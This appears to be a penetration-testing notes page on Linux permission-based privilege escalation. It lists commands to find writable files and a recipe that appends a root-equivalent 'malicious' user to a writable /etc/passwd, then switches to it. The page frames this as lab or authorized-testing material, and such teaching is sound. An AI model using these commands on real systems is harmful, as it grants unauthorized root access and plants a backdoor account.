---
title: "Linux File Permissions: Enumeration and Privilege Escalation"
description: >-
  Linux permission misconfiguration notes for writable files, /etc/passwd abuse, Smart Enumeration, and least privilege checks.
icon: shield-halved
layout:
  title:
    visible: true
---

# Permissions

Permission-based privilege escalation abuses writable files, weak ownership, exposed secrets, or sensitive paths that should only be controlled by root. Small permission mistakes can become direct root access when they affect authentication files or privileged execution paths.

## Methodology

* Find writable files and directories outside expected user-controlled locations.
* Check ownership and group permissions on sensitive files such as `/etc/passwd`, backups, scripts, and service configs.
* Use automated enumeration to catch hidden permission mistakes, then validate manually.

## Quick Checks

```bash
find / -writable 2>/dev/null
find /etc -writable -type f 2>/dev/null
ls -la /etc/passwd /etc/shadow 2>/dev/null
```

{% hint style="info" %}
Permission misconfigurations expose sensitive files, writable paths, or administrator-only actions to low-privileged users. Always validate writable files, ownership, group access, and execution context.
{% endhint %}

## Sensitive Writable Files

Prioritize writable system files, service configuration, backups, and scripts that root executes.

```bash
find /etc -writable -type f 2>/dev/null
find /etc/service/ -writable 2>/dev/null
find / -writable -name "*.service" 2>/dev/null
find / -writable -path "/etc/systemd/system/*" 2>/dev/null
```

### `/etc/passwd` Abuse

If `/etc/passwd` is writable, generate a controlled hash and add a temporary root-equivalent user only in a lab or authorized target:

```bash
openssl passwd -1 -salt xyz password123
echo 'malicious:$1$xyz$SomeHashedPasswordHere:0:0::/root:/bin/bash' >> /etc/passwd
su malicious
```

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-key" style="color:$primary;">:key:</i></h3></td><td><h4>Linux Permissions Calculator</h4></td><td>Search octal and symbolic permissions, convert modes, review SUID/SGID/sticky bits, and triage privilege escalation risk.</td><td><a href="linux-permissions-calculator.md">linux-permissions-calculator.md</a></td></tr><tr><td><h3><i class="fa-magnifying-glass" style="color:$primary;">:magnifying-glass:</i></h3></td><td><h4>Smart Enumeration</h4></td><td>Smart Enumeration Tool notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="smart-enumeration-linux-privilege-escalation.md">smart-enumeration-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-shield-halved" style="color:$primary;">:shield-halved:</i></h3></td><td><h4>Writable /etc/passwd</h4></td><td>Permission Management (/etc/passwd) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="etc-passwd-write-abuse-linux-privilege-escalation.md">etc-passwd-write-abuse-linux-privilege-escalation.md</a></td></tr></tbody></table>
